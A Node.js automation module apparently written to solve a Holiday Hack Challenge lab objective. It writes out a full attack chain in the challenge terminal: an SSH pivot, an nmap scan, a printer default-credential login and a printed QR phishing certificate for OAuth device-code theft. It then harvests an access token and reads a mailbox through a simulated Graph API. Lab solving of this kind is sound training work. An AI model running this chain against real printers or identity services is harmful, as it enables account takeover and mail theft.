'use strict';

// Reference-assisted, in-scope Frost Tower exercise. Credentials, OAuth
// tokens and the recovered flag remain in memory and are never recorded.
const path=require('node:path');
const {randomBytes}=require('node:crypto');
const tabs=require('./tab-scope.cjs');
const GATE='https://gatexor.2026.holidayhackchallenge.com';
const HOST=/^prishing-[a-z0-9-]+\.gx\.holidayhackchallenge\.com$/;
const sleep=ms=>new Promise(resolve=>setTimeout(resolve,ms));
const isChallenge=page=>{try{const u=new URL(page.url());return HOST.test(u.hostname)&&!u.port;}catch{return false;}};
const isGate=page=>{try{const u=new URL(page.url());return u.origin===GATE&&u.pathname==='/timey-whimey';}catch{return false;}};

async function scopedPage(game,predicate){
 const root=path.resolve(process.env.HHC_RUNTIME_ROOT||path.join(__dirname,'..'));
 const scope=await tabs.read(root),initial=new Set(scope?.initialIds||[]);
 const candidates=(await tabs.inventory(game.context())).filter(item=>!scope||!initial.has(item.id)).map(item=>item.page).filter(predicate);
 if(candidates.length>1)throw Error('Prishing surfaces ambiguous in active tab scope');
 return candidates[0]||null;
}

async function challengePage(game,{state,navigate}={}){
 let challenge=await scopedPage(game,isChallenge);
 if(challenge){await challenge.bringToFront();return {status:'opened',page:challenge};}
 let gate=await scopedPage(game,isGate);
 if(!gate){
  const opened=await require('./snackey-solver.cjs').openStoryTerminal(game,{state,navigate,terminalId:'termPrishing',origin:GATE,timeoutMs:15000});
  if(opened.status!=='opened')return opened;gate=opened.page;
 }
 if(!/Prishing/i.test(await gate.title()))return {status:'gate-mismatch'};
 const link=gate.locator('a[href*=".gx.holidayhackchallenge.com/"]');
 if(await link.count()===0){
  const launch=gate.getByRole('button',{name:'Time Travel (launch)',exact:true});
  if(await launch.count()!==1||await launch.isDisabled())return {status:'gate-launch-unavailable'};
  await gate.bringToFront();await launch.click();
  try{await link.waitFor({state:'visible',timeout:300000});}catch{return {status:'instance-unavailable'};}
 }
 if(await link.count()!==1)return {status:'challenge-link-ambiguous'};
 const target=await link.evaluate(node=>({host:new URL(node.href).hostname,target:node.target}));
 if(!HOST.test(target.host)||target.target!=='_blank')return {status:'challenge-link-untrusted'};
 const before=new Set(game.context().pages());await link.click();
 const deadline=Date.now()+25000;
 while(Date.now()<deadline){
  const pages=game.context().pages().filter(page=>!before.has(page)&&isChallenge(page));
  if(pages.length===1){challenge=pages[0];await challenge.bringToFront();
   try{await challenge.getByRole('link',{name:'Terminal',exact:true}).waitFor({state:'visible',timeout:120000});}catch{return {status:'challenge-start-timeout'};}
   return {status:'opened',page:challenge};}
  if(pages.length>1)return {status:'challenge-tabs-ambiguous'};
  await sleep(100);
 }
 return {status:'challenge-tab-unavailable'};
}

async function terminalRows(page){return page.locator('.xterm-rows > div').evaluateAll(nodes=>nodes.map(node=>node.textContent||'').filter(Boolean));}
async function waitRows(page,predicate,timeout=20000){const end=Date.now()+timeout;while(Date.now()<end){const rows=await terminalRows(page);if(predicate(rows))return rows;await sleep(150);}throw Error('Frostbite terminal response timed out');}
async function sendCommand(page,command,{prompt='user@compromised-host:~$',timeout=20000}={}){
 const input=page.locator('.xterm-helper-textarea');if(await input.count()!==1)throw Error('Frostbite terminal input ambiguous');
 const marker=`HHC_DONE_${randomBytes(4).toString('hex')}`;
 await input.click();await page.keyboard.type(`${command}; echo ${marker}`);await page.keyboard.press('Enter');
 return waitRows(page,rows=>exactRow(rows,marker)&&rows.at(-1)?.includes(prompt),timeout);
}
function exactRow(rows,value){return rows.some(row=>row.trim()===value);}
function httpCode(rows){return [...rows].reverse().find(row=>/^HTTP=\d+/.test(row))?.match(/HTTP=(\d+)/)?.[1]||null;}

async function pivotAndPrint(page,{record=async()=>{}}={}){
 const host=new URL(page.url()).hostname;if(!HOST.test(host))throw Error('Prishing host not trusted');
 const terminal=page.getByRole('link',{name:'Terminal',exact:true});if(await terminal.count()!==1)throw Error('Frostbite terminal link ambiguous');
 await terminal.click();
 let rows=await waitRows(page,rows=>rows.at(-1)?.includes('attacker@cloud-vm:~$')||rows.at(-1)?.includes('user@compromised-host:~$'));
 const input=page.locator('.xterm-helper-textarea');
 if(!rows.at(-1)?.includes('user@compromised-host:~$')){
  await input.click();await page.keyboard.type('ssh -p 2222 user@localhost');await page.keyboard.press('Enter');
  rows=await waitRows(page,rows=>rows.at(-1)?.includes('user@compromised-host:~$')||rows.at(-1)?.includes('Are you sure you want to continue connecting'),15000);
  if(rows.at(-1)?.includes('Are you sure')){
   await input.click();await page.keyboard.type('yes');await page.keyboard.press('Enter');
   rows=await waitRows(page,rows=>rows.at(-1)?.includes('user@compromised-host:~$'),15000);
  }
 }
 if(!rows.at(-1)?.includes('user@compromised-host:~$'))throw Error('Internal SSH pivot not verified');
 await record('prishing_internal_pivot',{verified:true});

 rows=await sendCommand(page,'nmap -p 80,9100 10.10.1.50 | grep -E "80/tcp|9100/tcp|Nmap done"');
 if(!rows.some(row=>/^80\/tcp\s+open/.test(row))||!rows.some(row=>/^9100\/tcp\s+open/.test(row)))throw Error('Yuleprint printer ports not observed');
 rows=await sendCommand(page,"curl -sS --max-time 5 http://10.10.1.50/api/status | grep -o 'Yuleprint FrostJet MFP 5200'");
 if(!exactRow(rows,'Yuleprint FrostJet MFP 5200'))throw Error('Printer identity differs from reference');
 rows=await sendCommand(page,'curl -sS --max-time 5 http://10.10.1.50/login | grep -Eo "(name|action)=\\\"[^\\\"]+\\\"" | head -20');
 if(!exactRow(rows,'name="username"')||!exactRow(rows,'name="password"')||!exactRow(rows,'action="/login"'))throw Error('Printer login form differs from reference');
 rows=await sendCommand(page,'curl -sS -o /dev/null -w "HTTP=%{http_code} REDIRECT=%{redirect_url}\\n" -c /tmp/hhc-prishing-cookie -d "username=admin&password=admin" http://10.10.1.50/login');
 if(httpCode(rows)!=='302'||!rows.some(row=>/^HTTP=302.*\/admin\b/.test(row)))throw Error('Printer default login not verified');
 await record('prishing_printer_login',{verified:true,credentialSource:'reference-assisted'});

 const check="curl -sS --max-time 5 -b /tmp/hhc-prishing-cookie http://10.10.1.50/admin/logs | python3 -c 'import sys,re;h=sys.stdin.read();r=re.findall(r\"<tr.*?</tr>\",h,re.I|re.S);print(\"TARGET_ROWS=\"+str(sum(\"jfrostington\" in x.lower() and \"frostlink engineering\" in x.lower() for x in r)))'";
 rows=await sendCommand(page,check);
 const targetRows=Number(rows.find(row=>/^TARGET_ROWS=\d+$/.test(row))?.split('=')[1]);
 if(!Number.isInteger(targetRows)||targetRows<1)throw Error('FrostLink Engineering user not identified in printer logs');
 await record('prishing_printer_logs',{targetVerified:true});

 for(const command of [
  `qrencode -o /tmp/prish-qr.png 'http://${host}:5000/claim?user=jfrostington'`,
  'python3 /opt/tools/create_certificate.py -t jfrostington -q /tmp/prish-qr.png -o /tmp/prish-cert.pdf',
  'test -s /tmp/prish-cert.pdf && echo HHC_CERT_READY'
 ])rows=await sendCommand(page,command);
 if(!exactRow(rows,'HHC_CERT_READY'))throw Error('QR certificate not generated');
 rows=await sendCommand(page,'curl -sS --max-time 20 -o /tmp/prish-print-result.html -w "HTTP=%{http_code}\\n" -b /tmp/hhc-prishing-cookie -F "file=@/tmp/prish-cert.pdf;type=application/pdf" http://10.10.1.50/admin/direct-print',{timeout:30000});
 if(httpCode(rows)!=='200')throw Error('Printer did not accept the QR certificate');
 await record('prishing_print_delivery',{httpAccepted:true,qrTargetValidated:true});
 return {host,networkScanObserved:true,printerLoginObserved:true,logTargetObserved:true,printAccepted:true};
}

async function serviceLink(page,url){
 const link=page.locator(`a[href="${url}"]`);
 if(await link.count()===1&&await link.isVisible())return link;
 const target=new URL(url),section=target.port==='5000'?'services':target.port==='8083'?'bookmarks':null;
 if(!section)throw Error('Frostbite service section unavailable');
 const navigation=page.locator(`a[href="#/${section}"]`).first();
 if(await navigation.count()!==1)throw Error('Frostbite service navigation unavailable');
 await navigation.click();
 try{await link.waitFor({state:'visible',timeout:8000});}catch{throw Error(`Expected Frostbite service link unavailable in ${section}`);}
 if(await link.count()!==1)throw Error('Expected Frostbite service link ambiguous');
 return link;
}
async function openExternal(page,game,url,predicate){
 const link=await serviceLink(page,url);
 const before=new Set(game.context().pages());await link.click();const end=Date.now()+12000;
 while(Date.now()<end){const matches=game.context().pages().filter(candidate=>!before.has(candidate)&&predicate(candidate));
  if(matches.length===1){await matches[0].bringToFront();return matches[0];}
  if(matches.length>1)throw Error('Multiple service tabs opened');await sleep(100);}
 throw Error('Frostbite service tab unavailable');
}

async function authorisedToken(monitor,{timeout=60000}={}){
 const end=Date.now()+timeout;
 while(Date.now()<end){
  const status=await monitor.evaluate(async()=>{
   const rows=[...document.querySelectorAll('tbody tr')].filter(row=>/jfrostington/i.test(row.cells[1]?.innerText||'')&&/authorized/i.test(row.cells[3]?.innerText||''));
   if(rows.length!==1)return {ready:false,count:rows.length};
   const id=rows[0].cells[0]?.innerText.trim();if(!/^[a-f0-9]{8,64}$/i.test(id||''))throw Error('Device-code session id invalid');
   const response=await fetch('/api/session/'+id),data=await response.json();
   if(!response.ok||data.status!=='authorized'||typeof data.tokens?.access_token!=='string')return {ready:false};
   return {ready:true,token:data.tokens.access_token};
  });
  if(status.ready)return status.token;
  await sleep(1000);await monitor.reload({waitUntil:'domcontentloaded'});
 }
 throw Error('Simulated device authorisation not observed');
}

async function graphFlag(graph,token){
 const tokenInput=graph.locator('input[placeholder^="eyJ0eXAi"]'),apply=graph.getByRole('button',{name:'Apply',exact:true});
 const query=graph.locator('input[placeholder="https://graph.snowsoft.np/v1.0/me"]'),run=graph.getByRole('button',{name:'Run query',exact:true});
 await query.waitFor({state:'visible',timeout:20000});
 if(await tokenInput.count()===1&&await tokenInput.isVisible()){
  if(await apply.count()!==1)throw Error('Graph token Apply control ambiguous');
  await tokenInput.fill(token);await apply.click();
  await tokenInput.waitFor({state:'hidden',timeout:10000});
 }else if(await tokenInput.count()!==0||await apply.count()!==0)throw Error('Graph token controls ambiguous');
 if(await query.count()!==1||await run.count()!==1)throw Error('Graph query controls ambiguous');
 await graph.getByRole('button',{name:'Profile',exact:true}).click();
 const profile=await waitRowsGraph(graph);
 if(!profile)throw Error('Graph profile not verified');
 await graph.getByRole('button',{name:'Mail',exact:true}).click();
 const list=await waitGraphJson(graph,data=>Array.isArray(data?.value)&&data.value.length>0);
 const messages=list.value.filter(item=>/Project Permafrost/i.test(item.subject||''));
 if(messages.length!==1||!/^msg-\d+$/.test(messages[0].id||''))throw Error('Project Permafrost message not unique');
 await query.fill(`https://graph.snowsoft.np/v1.0/me/messages/${messages[0].id}`);await run.click();
 const message=await waitGraphJson(graph,data=>data?.id===messages[0].id);
 const raw=JSON.stringify(message),flags=[...new Set(raw.match(/HHC26\{[A-Za-z0-9_!@#$%^&*+.-]{4,120}\}/g)||[])];
 if(!/Project Permafrost/i.test(raw)||flags.length!==1)throw Error('Authorisation phrase not recovered from live mailbox');
 return {flag:flags[0],messageId:messages[0].id,mailCount:list.value.length};
}
async function waitGraphJson(graph,predicate,timeout=30000){const end=Date.now()+timeout;while(Date.now()<end){
 const values=await graph.locator('pre').evaluateAll(nodes=>nodes.map(node=>{try{return JSON.parse(node.textContent)}catch{return null}}).filter(Boolean));
 const found=values.find(predicate);if(found)return found;await sleep(150);}throw Error('Graph API response not observed');}
async function waitRowsGraph(graph){
 await graph.waitForFunction(()=>/jfrostington/i.test(document.body.innerText)&&/FrostLink Engineering/i.test(document.body.innerText),null,{timeout:30000});
 return true;
}

async function submitStoryFlag(game,flag,{rehearsal=false}={}){
 if(!/^HHC26\{[A-Za-z0-9_!@#$%^&*+.-]{4,120}\}$/.test(flag))throw Error('Live mailbox flag format invalid');
 await game.goto('https://2026.holidayhackchallenge.com/badge?section=objective&id=objPrishing',{waitUntil:'domcontentloaded'});
 try{
  const item=game.locator('.badge-item.selected.objective');await item.waitFor({state:'attached',timeout:15000});
  if(await item.count()!==1||!await game.locator('.gamemode-normal').count())return {status:'story-badge-unavailable'};
  if(await item.evaluate(node=>node.classList.contains('completed')))return {status:'already-complete',priorCompleted:true};
  if(rehearsal)return {status:'fresh-badge-required',priorCompleted:false};
  const answer=item.locator('input[type="text"],textarea'),submit=item.getByRole('button',{name:'Submit',exact:true});
  if(await answer.count()!==1||await submit.count()!==1)return {status:'badge-controls-ambiguous'};
  await answer.fill(flag);await submit.click();
  try{await game.locator('.badge-item.selected.objective.completed').waitFor({state:'attached',timeout:6000});return {status:'accepted',priorCompleted:false};}
  catch{return {status:'answer-unverified',priorCompleted:false};}
 }finally{
  const exit=game.locator('.badge a[href="/"]').filter({hasText:/^\[Exit\]$/});if(await exit.count()===1)await exit.click();
  await game.locator('.ent.player.me[data-location]').waitFor({state:'attached',timeout:15000});
 }
}

async function solvePrishingStory(game,{state,navigate,talk,record=async()=>{},rehearsal=false}={}){
 if(typeof state!=='function'||typeof navigate!=='function'||typeof talk!=='function')return {status:'story-actions-unavailable'};
 let scene=await state(game);
 if(!scene.progression?.tokens?.includes('termPrishing_unlocked')){
  const tinsel=(scene.npcs||[]).filter(npc=>/tinselupatree/i.test(npc.id||''));
  if(scene.area!=='command'||tinsel.length!==1)return {status:'tinsel-briefing-required'};
  await navigate(game,tinsel[0]);const dialogue=await talk(game,tinsel[0].id);
  if(!dialogue||['blocked','error'].includes(dialogue.status))return {status:'tinsel-dialogue-unverified'};
  await require('./exploration.cjs').closeDialogue(game);scene=await state(game);
  if(!scene.progression?.tokens?.includes('termPrishing_unlocked'))return {status:'prishing-terminal-locked'};
 }
 const opened=await challengePage(game,{state,navigate});if(opened.status!=='opened')return opened;
 const challenge=opened.page,chain=await pivotAndPrint(challenge,{record}),host=chain.host;
 const monitor=await openExternal(challenge,game,`http://${host}:5000/admin`,page=>{try{const u=new URL(page.url());return u.hostname===host&&u.port==='5000'&&u.pathname==='/admin';}catch{return false}});
 const token=await authorisedToken(monitor);await record('prishing_device_authorisation',{authorised:true,targetValidated:true});
 const graph=await openExternal(challenge,game,`http://${host}:8083/explorer`,page=>{try{const u=new URL(page.url());return u.hostname===host&&u.port==='8083'&&u.pathname==='/explorer';}catch{return false}});
 const mail=await graphFlag(graph,token);await record('prishing_mailbox_access',{profileVerified:true,mailCount:mail.mailCount,messageId:mail.messageId,flagFormatVerified:true});
 const submission=await submitStoryFlag(game,mail.flag,{rehearsal});
 return {status:['accepted','already-complete'].includes(submission.status)?'technical-complete':submission.status,
  referenceAssisted:true,networkScanObserved:chain.networkScanObserved,printerLoginObserved:chain.printerLoginObserved,
  logTargetObserved:chain.logTargetObserved,printAccepted:chain.printAccepted,deviceAuthorised:true,
  profileVerified:true,messageRecovered:true,flagFormatVerified:true,submission};
}

module.exports={GATE,HOST,scopedPage,challengePage,terminalRows,waitRows,sendCommand,exactRow,httpCode,pivotAndPrint,serviceLink,authorisedToken,graphFlag,submitStoryFlag,solvePrishingStory};
